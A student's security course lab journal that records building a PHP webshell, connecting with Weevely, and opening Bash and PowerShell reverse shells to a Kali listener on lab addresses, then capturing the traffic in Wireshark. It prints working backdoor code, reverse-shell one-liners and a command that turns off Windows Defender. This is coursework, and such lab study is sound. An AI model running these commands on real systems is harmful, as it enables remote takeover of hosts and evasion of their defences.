# SEC335 - Technical Journal

## **Class Activity 8.1 - Weevely & Reverse Shells**

### **📌 Overview**
In this lab, we explored **Weevely**, a PHP-based webshell that allows command execution on a remote server. The goal was to upload a backdoor to the **Pippen** server, establish a connection, and analyze traffic using **Wireshark**.

---

### **🔧 Steps Performed**

#### **Step 1: Uploading the Webshell**
1. **SSH into Pippen**
    ```bash
    ssh root@10.0.5.25
    ```
2. **Create a simple PHP backdoor**:
    ```bash
    echo '<?php system($_GET["cmd"]); ?>' > /var/www/html/shell.php
    chmod 755 /var/www/html/shell.php
    ```
3. **Restart Apache to ensure the file is accessible**:
    ```bash
    systemctl restart httpd
    ```

#### **Step 2: Establishing a Weevely Connection**
1. Generate a **Weevely agent** on Kali:
    ```bash
    weevely generate strongpassword weevely.php
    ```
2. Upload the **weevely.php** to the target server.
3. Connect using Weevely:
    ```bash
    weevely http://10.0.5.25/weevely.php strongpassword
    ```
4. Verify connection:
    ```bash
    whoami
    pwd
    ```

#### **Step 3: Capturing Traffic with Wireshark**
1. Open **Wireshark**.
2. Apply a display filter:
    ```
    http.request.method == "GET"
    ```
3. Capture the request when executing a command like `whoami`.

#### **Challenges Faced & Solutions**
- **Weevely session failed** → Fixed by ensuring correct permissions & using `chmod 755`.
- **No response from shell.php** → Resolved by restarting Apache (`systemctl restart httpd`).

#### **📸 Screenshots Captured:**

![image](https://github.com/user-attachments/assets/e4e2950d-acec-470e-b02a-2b55bdb6fd8f)

- Wireshark traffic capture.
![image](https://github.com/user-attachments/assets/b72084ca-5c01-4de4-bbf2-9016318f81e8)


---

## **Class Activity 8.2 - Reverse Shells**

### **📌 Overview**
This lab focused on various **reverse shell techniques**, including **Bash, Netcat, Python, and PowerShell reverse shells**, and capturing them using **Wireshark**.

---

### **🔧 Steps Performed**

#### **Step 1: Bash Reverse Shell on Linux**

1. **Identify Kali’s IP:**
    ```bash
    ip a | grep eth0
    ```
    *Example output: 10.0.17.45*
2. **Setup a Netcat Listener on Kali**:
    ```bash
    nc -lnvp 4449
    ```
3. **Execute Reverse Shell from Target (Rocky Linux)**:
    ```bash
    bash -i >& /dev/tcp/10.0.17.45/4449 0>&1
    ```
4. **Confirm access:**
    ```bash
    whoami
    ```

#### **Step 2: Reverse Shell on Pippen**
1. **Upload backdoor to Pippen**:
    ```bash
    echo '<?php system($_GET["cmd"]); ?>' > /var/www/html/revshell.php
    chmod 755 /var/www/html/revshell.php
    ```
2. **Invoke reverse shell using curl:**
    ```bash
    curl "http://10.0.5.25/revshell.php?cmd=bash -i >& /dev/tcp/10.0.17.45/4449 0>&1"
    ```

#### **Step 3: PowerShell Reverse Shell on Windows**

1. **Disable Windows Defender:**
    ```powershell
    Set-MpPreference -DisableRealtimeMonitoring $true
    ```
2. **Setup a Netcat Listener on Kali:**
    ```bash
    nc -lnvp 4449
    ```
3. **Run PowerShell Reverse Shell:**
    ```powershell
    powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.45',4449); $stream = $client.GetStream(); [byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){$data= (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i); $sendback = (iex $data 2>&1 | Out-String); $sendback2 = $sendback + 'PS ' + (pwd).Path + '> '; $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2); $stream.Write($sendbyte,0,$sendbyte.Length); $stream.Flush()}; $client.Close()"
    ```
4. **Confirm connection**:
    ```powershell
    whoami
    ```

#### **Step 4: Capturing Traffic in Wireshark**
1. **Set Wireshark filter**:
    ```
    tcp.port == 4449
    ```
2. **Capture a command execution (`whoami`)**.

#### **Challenges Faced & Solutions**
- **PowerShell blocked execution** → Disabled AV using `Set-MpPreference -DisableRealtimeMonitoring $true`.
- **Netcat not found on Pippen** → Used a **Bash reverse shell** instead.

#### **📸 Screenshots Captured:**
- Successful reverse shell on Kali.
![image](https://github.com/user-attachments/assets/2fcdcabb-1fe3-43e3-b4b2-50faa7214c2d)

- Wireshark TCP stream capture.

![image](https://github.com/user-attachments/assets/2b8edab3-1fb7-4f43-ac26-0eb96d66e983)


---

## **Reflections & Learnings**
- The importance of **privilege escalation** in post-exploitation.
- How **defensive security tools** (e.g., Windows Defender) block attacks.
- Real-world **network traffic analysis** using Wireshark.

---
